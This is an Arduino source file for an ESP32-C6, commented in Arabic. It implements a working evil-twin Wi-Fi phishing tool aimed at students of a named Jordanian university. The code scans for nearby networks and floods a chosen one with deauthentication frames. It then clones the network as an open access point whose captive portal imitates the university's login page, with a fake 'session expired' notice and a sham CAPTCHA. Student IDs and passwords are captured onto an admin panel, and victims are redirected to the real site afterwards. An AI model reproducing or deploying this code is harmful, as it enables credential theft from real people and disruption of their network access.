#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include "esp_wifi.h"

// --- ضع أكواد الـ Base64 هنا (تأكد أنها تبدأ بـ data:image/png;base64,) ---
const char* logoJUST_DATA = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAW4AAABMCAYAAABNsV0G..."; // كود الـ 19k
const char* lockIcon_DATA = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAD4AAAA+CAYAAAB..."; // كود الـ 8k

// هيكل الشبكة
typedef struct {
  String ssid;
  uint8_t ch;
  uint8_t bssid[6];
} _Network;

const byte DNS_PORT = 53;
DNSServer dnsServer;
WebServer webServer(80);

_Network _networks[16];
_Network _selectedNetwork;
bool hotspot_active = false;
String _capturedData = "لا يوجد بيانات بعد";

// تحويل الـ MAC Address لنص
String bytesToStr(const uint8_t* b, uint32_t size) {
  String str;
  for (uint32_t i = 0; i < size; i++) {
    if (b[i] < 0x10) str += "0";
    str += String(b[i], HEX);
    if (i < size - 1) str += ":";
  }
  return str;
}
String successPage(String studentID) {
  String html = "<!DOCTYPE html><html lang='ar' dir='rtl'><head>";
  html += "<meta charset='UTF-8'><meta name='viewport' content='width=device-width,initial-scale=1'>";
  html += "<style>";
  html += "body { font-family: sans-serif; background-color: #f4f4f4; margin: 0; padding: 0; text-align: center; }";
  html += ".top-header { background: #1a2a3a; padding: 15px; border-bottom: 4px solid #f1c40f; color: white; font-weight: bold; }";
  html += ".card { background: white; margin: 50px auto; width: 90%; max-width: 450px; padding: 30px; border-radius: 12px; box-shadow: 0 4px 15px rgba(0,0,0,0.1); border-top: 5px solid #28a745; }";
  html += ".id-box { background: #e9ecef; padding: 15px; border-radius: 8px; font-weight: bold; color: #1a2a3a; font-size: 22px; margin: 20px 0; border: 1px dashed #1a2a3a; }";
  html += ".footer { color: #888; font-size: 11px; margin-top: 40px; }";
  html += ".success-icon { color: #28a745; font-size: 50px; margin-bottom: 10px; }";
  html += "</style></head><body>";
  
  html += "<div class='top-header'>بوابة المصادقة - JUST WiFi</div>";
  html += "<div class='card'>";
  html += "<div class='success-icon'>✓</div>";
  html += "<h2 style='color:#28a745; margin-top:0;'>تم تجديد الجلسة بنجاح</h2>";
  html += "<p style='color:#555;'>تم تحديث بيانات الوصول الخاصة بالرقم الجامعي:</p>";
  html += "<div class='id-box'>" + studentID + "</div>";
  html += "<p style='color:#666; line-height:1.6;'>يمكنك الآن الاستمرار في استخدام شبكة الجامعة وتصفح المواقع بشكل آمن. تم تفعيل الجلسة لمدة 24 ساعة القادمة.</p>";
  html += "<p style='font-size:12px; color:#999; margin-top:20px;'>سيتم تحويلك لصفحة الجامعة الرئيسية تلقائياً...</p>";
  html += "</div>";
  html += "<div class='footer'>مركز تكنولوجيا المعلومات - جامعة العلوم والتكنولوجيا &copy; 2026</div>";
  
  // توجيه لموقع الجامعة الحقيقي بعد 4 ثواني
  html += "<script>setTimeout(function(){ window.location.href = 'https://www.just.edu.jo'; }, 4000);</script>";
  html += "</body></html>";
  
  return html;
}
// صفحة الـ Phishing (بوابة JUST WiFi)
String indexPage() {
  String html = "<!DOCTYPE html><html lang='ar' dir='rtl'><head>";
  html += "<meta charset='UTF-8'><meta name='viewport' content='width=device-width,initial-scale=1'>";
  html += "<style>";
  html += "body { font-family: sans-serif; background-color: #fff; margin: 0; padding: 0; }";
  html += ".top-header { background: #1a2a3a; padding: 10px 40px; display: flex; justify-content: space-between; align-items: center; border-bottom: 4px solid #f1c40f; color: white; }";
  html += ".site-title { font-size: 18px; font-weight: bold; }";
  html += ".ContentDiv { padding: 20px; max-width: 1100px; margin: auto; }";
  html += ".NoteDiv { background: #fff; border: 1px solid #d9534f; padding: 15px; margin-bottom: 20px; border-radius: 8px; position: relative; font-size: 13px; color: #a94442; }";
  html += ".NoteTitle { background: #d9534f; color: #fff; padding: 2px 10px; font-weight: bold; position: absolute; top: -12px; right: 15px; border-radius: 4px; }";
  html += ".LoginCard { background: #2c3e50; border-radius: 15px; width: 100%; max-width: 430px; margin: 20px auto; overflow: hidden; box-shadow: 0 8px 20px rgba(0,0,0,0.3); }";
  html += ".LoginHeader { padding: 20px; text-align: center; color: #fff; border-bottom: 1px solid #444; display: flex; align-items: center; justify-content: center; }";
  html += ".LoginHeader img { width: 35px; margin-left: 10px; }";
  html += ".LoginBody { padding: 25px; }";
  html += ".input-group { margin-bottom: 15px; display: flex; align-items: center; }";
  html += ".input-group label { color: #fff; width: 35%; font-size: 14px; }";
  html += ".Control_Textbox { width: 65%; padding: 10px; border-radius: 6px; border: none; text-align: center; font-size: 16px; }";
  html += ".btn-submit { background: #f1c40f; color: #000; border: none; padding: 12px; width: 100%; border-radius: 6px; font-weight: bold; cursor: pointer; font-size: 16px; }";
  html += ".captcha-container { background: #f9f9f9; border: 1px solid #d3d3d3; border-radius: 3px; padding: 10px; margin-bottom: 15px; display: flex; align-items: center; justify-content: space-between; }";
  html += ".MainFooter { background: #1a2a3a; color: #fff; text-align: center; padding: 15px; font-size: 11px; margin-top: 40px; }";
  html += "</style></head><body>";

  html += "<div class='top-header'><span>بوابة تسجيل الدخول للإنترنت - JUST WiFi</span>";
  html += "<div><img src='" + String(logoJUST_DATA) + "' height='50'></div></div>";

  html += "<div class='ContentDiv'>";
  html += "<div class='NoteDiv'><span class='NoteTitle'>تنبيه الأمان</span>عزيزي المستخدم، انتهت جلسة الاتصال الحالية. يرجى إعادة تسجيل الدخول للمتابعة وتجنب انقطاع الخدمة.</div>";

  html += "<div class='LoginCard'><div class='LoginHeader'><img src='" + String(lockIcon_DATA) + "'><span>المصادقة للوصول للشبكة</span></div>";
  html += "<div class='LoginBody'><form action='/' method='post'>";
  html += "<div class='input-group'><label>رقم الطالب</label><input type='text' name='student_id' class='Control_Textbox' placeholder='الرقم التسلسلي' required></div>";
  html += "<div class='input-group'><label>كلمة المرور</label><input type='password' name='student_pass' class='Control_Textbox' placeholder='**********' required></div>";
  
  html += "<div class='captcha-container'><div><input type='checkbox' required> <span style='font-size:13px; color:#555; margin-right:5px;'>أنا لست برنامج روبوت</span></div>";
  html += "<div style='text-align:center'><img src='https://upload.wikimedia.org/wikipedia/commons/a/ae/Cloudflare_Logo.svg' width='15'><br><span style='font-size:8px; color:#999;'>خصوصية</span></div></div>";

  html += "<input type='submit' class='btn-submit' value='تسجيل الدخول والمتابعة'></form></div></div></div>";
  html += "<div class='MainFooter'>مركز تكنولوجيا المعلومات - جامعة العلوم والتكنولوجيا الأردنية &copy; 2026</div></body></html>";
  
  return html;
}

// لوحة تحكم الأدمن
String adminPage() {
  String html = "<html><head><meta charset='UTF-8'><meta name='viewport' content='width=device-width,initial-scale=1'><style>";
  html += "body{font-family:sans-serif;padding:20px;background:#f4f4f4;direction:rtl;text-align:right;}";
  html += "table{width:100%;border-collapse:collapse;background:white;margin-bottom:20px;box-shadow:0 2px 5px rgba(0,0,0,0.1);} td,th{padding:12px;border:1px solid #ddd;text-align:right;}";
  html += "th{background:#1a2a3a;color:white;}";
  html += ".btn{padding:10px 15px;color:white;text-decoration:none;border-radius:5px;display:inline-block;margin:5px;font-weight:bold;cursor:pointer;border:none;font-size:14px;}";
  html += ".start{background:#d32f2f;width:100%;text-align:center;font-size:18px;margin-top:10px;} .select{background:#1976d2;} .refresh{background:#388e3c;} .manual-btn{background:#555;}";
  html += "input[type='text']{padding:10px;width:calc(100% - 130px);border-radius:5px;border:1px solid #ccc;box-sizing:border-box;}";
  html += ".card{background:white;padding:20px;border-radius:10px;border:1px solid #ccc;margin-bottom:20px;}";
  html += "</style></head><body>";
  
  html += "<h1>لوحة تحكم JUST - ESP32-C6</h1>";
  
  // زر التحديث
  html += "<a class='btn refresh' href='/refresh'>🔄 تحديث وبحث عن شبكات</a><br><br>";
  
  // جدول الشبكات الممسوحة
  html += "<table><tr><th>اسم الشبكة (SSID)</th><th>القناة</th><th>الإجراء</th></tr>";
  int n = WiFi.scanComplete();
  if (n <= 0) {
    html += "<tr><td colspan='3' style='text-align:center;'>لا يوجد شبكات، اضغط تحديث وانتظر ثواني</td></tr>";
  } else {
    for (int i = 0; i < n && i < 16; i++) {
      String ssid = WiFi.SSID(i);
      String bssid_str = bytesToStr(WiFi.BSSID(i), 6);
      html += "<tr><td>" + ssid + "</td><td>" + String(WiFi.channel(i)) + "</td>";
      html += "<td><a class='btn select' href='/?ap=" + bssid_str + "'>إستهداف</a></td></tr>";
    }
  }
  html += "</table>";

  // --- جزئية الإدخال اليدوي الجديدة ---
  html += "<div style='background:white; padding:15px; border-radius:10px; border:1px solid #ccc; margin-top:20px;'>";
  html += "<h4 style='margin-top:0;'>إدخال اسم الشبكة يدوياً:</h4>";
  html += "<form action='/' method='get' style='display:flex; gap:10px;'>";
  html += "<input type='text' name='manual_ssid' placeholder='اكتب SSID هنا...' style='flex:1; padding:10px; border:1px solid #ddd; border-radius:5px;'>";
  html += "<input type='submit' value='تحديد كهدف' style='background:#555; color:white; border:none; padding:10px 20px; border-radius:5px; cursor:pointer;'>";
  html += "</form></div>";

  // قسم حالة الهجوم وزر البدء
  html += "<div class='card'>";
  if (_selectedNetwork.ssid != "") {
    html += "<p style='font-size:16px;'>الهدف الحالي: <b style='color:#d32f2f;'>" + _selectedNetwork.ssid + "</b></p>";
    // بعد سطر _selectedNetwork.ssid
    html += "<a class='btn deauth' href='/?deauth=start'>⚡ Deauth Attack</a>";
    html += "<a class='btn start' href='/?hotspot=start'>🚀 START ATTACK (بدء الهجوم)</a>";
  } else {
    html += "<p style='color:gray;'>يرجى اختيار شبكة من الجدول أو إدخالها يدوياً لبدء الهجوم.</p>";
  }
  html += "</div>";
  
  // عرض البيانات المسحوبة
  html += "<div style='background:#f1c40f;padding:20px;border-radius:10px;border:2px solid #333;'>";
  html += "<b>البيانات المسحوبة (Captured Data):</b><br><br>" + _capturedData + "</div>";
  
  html += "</body></html>";
  return html;
}
// ========== دوال Deauthentication ==========
void sendDeauthPacket(uint8_t* bssid, uint8_t* client_mac, uint8_t channel, uint8_t reason_code) {
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  
  uint8_t deauth_packet[26] = {
    0xC0, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, reason_code, 0x00
  };
  
  memcpy(&deauth_packet[10], bssid, 6);
  memcpy(&deauth_packet[16], bssid, 6);
  memcpy(&deauth_packet[4], client_mac, 6);
  
  esp_wifi_80211_tx(WIFI_IF_STA, deauth_packet, sizeof(deauth_packet), false);
  delay(1);
}

void deauthAttack(uint8_t* bssid, uint8_t channel, int packets) {
  uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  Serial.println("[DEAUTH] Sending " + String(packets) + " packets...");
  for (int i = 0; i < packets; i++) {
    sendDeauthPacket(bssid, broadcast, channel, 7);
    if (i % 10 == 0) Serial.print(".");
    delay(10);
  }
  Serial.println("\n[DEAUTH] Done!");
}
void handleIndex() {
  // Deauth Attack
if (webServer.hasArg("deauth")) {
  if (_selectedNetwork.ssid != "") {
    WiFi.mode(WIFI_MODE_STA);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous(false);
    deauthAttack(_selectedNetwork.bssid, _selectedNetwork.ch, 32);
  }
  webServer.sendHeader("Location", "/");
  webServer.send(302, "text/plain", "");
  return;
}
  // استقبال الاسم يدوياً
  if (webServer.hasArg("manual_ssid")) {
    _selectedNetwork.ssid = webServer.arg("manual_ssid");
    _selectedNetwork.ch = 1;
    memset(_selectedNetwork.bssid, 0, 6);
    Serial.println("Target set manually to: " + _selectedNetwork.ssid);
    webServer.sendHeader("Location", "/");
    webServer.send(302, "text/plain", "");
    return;
  }

  // معالجة اختيار الشبكة من الجدول (BSSID)
  if (webServer.hasArg("ap")) {
    String targetBSSID = webServer.arg("ap");
    int n = WiFi.scanComplete();
    if (n > 0) {
      for (int i = 0; i < n; i++) {
        if (bytesToStr(WiFi.BSSID(i), 6) == targetBSSID) {
          _selectedNetwork.ssid = WiFi.SSID(i);
          _selectedNetwork.ch = WiFi.channel(i);
          memcpy(_selectedNetwork.bssid, WiFi.BSSID(i), 6);
          break;
        }
      }
    }
    webServer.sendHeader("Location", "/");
    webServer.send(302, "text/plain", "");
    return;
  }

  // معالجة بدء الهجوم
  if (webServer.hasArg("hotspot")) {
    if (webServer.arg("hotspot") == "start" && _selectedNetwork.ssid != "") {
      hotspot_active = true;
      WiFi.softAPdisconnect(true);
      delay(500);
      WiFi.softAP(_selectedNetwork.ssid.c_str());
      Serial.println("⚠️ Attack started on: " + _selectedNetwork.ssid);
    } else if (webServer.arg("hotspot") == "stop") {
      // إضافة خيار إيقاف الهجوم يدوياً
      hotspot_active = false;
      WiFi.softAPdisconnect(true);
      delay(500);
      WiFi.softAP("Config_Node", "12345678");
      dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());
      Serial.println("✅ Attack stopped, back to Config_Node");
    } else {
      hotspot_active = false;
      WiFi.softAPdisconnect(true);
      WiFi.softAP("Config_Node", "12345678");
    }
    webServer.sendHeader("Location", "/");
    webServer.send(302, "text/plain", "");
    return;
  }

  // عرض الصفحات حسب الحالة
  if (!hotspot_active) {
    webServer.send(200, "text/html", adminPage());
  } else {
    // وضع الهجوم نشط
    if (webServer.hasArg("student_id")) {
      // جلب البيانات
      String studentID = webServer.arg("student_id");
      String studentPass = webServer.arg("student_pass");
      
      _capturedData = "الرقم: " + studentID + " | كلمة المرور: " + studentPass;
      
      Serial.println("========== DATA CAPTURED ==========");
      Serial.println("Student ID: " + studentID);
      Serial.println("Password: " + studentPass);
      Serial.println("Target Network: " + _selectedNetwork.ssid);
      Serial.println("===================================");
      
      // ✅ إيقاف الهجوم وإعادة تشغيل شبكة التحكم
      hotspot_active = false;
      WiFi.softAPdisconnect(true);
      delay(500);
      WiFi.softAP("Config_Node", "12345678");
      dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());
      Serial.println("✅ Hotspot stopped, returned to Config_Node");
      
      // عرض صفحة النجاح
      webServer.send(200, "text/html", successPage(studentID));
      
    } else {
      webServer.send(200, "text/html", indexPage());
    }
  }
}
void setup() {
  Serial.begin(115200);
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP("Config_Node", "12345678");
  dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());
  webServer.on("/", handleIndex);
  webServer.onNotFound(handleIndex);
  webServer.begin();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous(false);
  // ابدأ المسح فور تشغيل الجهاز
  WiFi.scanNetworks(true); 
}

void loop() {
  dnsServer.processNextRequest();
  webServer.handleClient();
}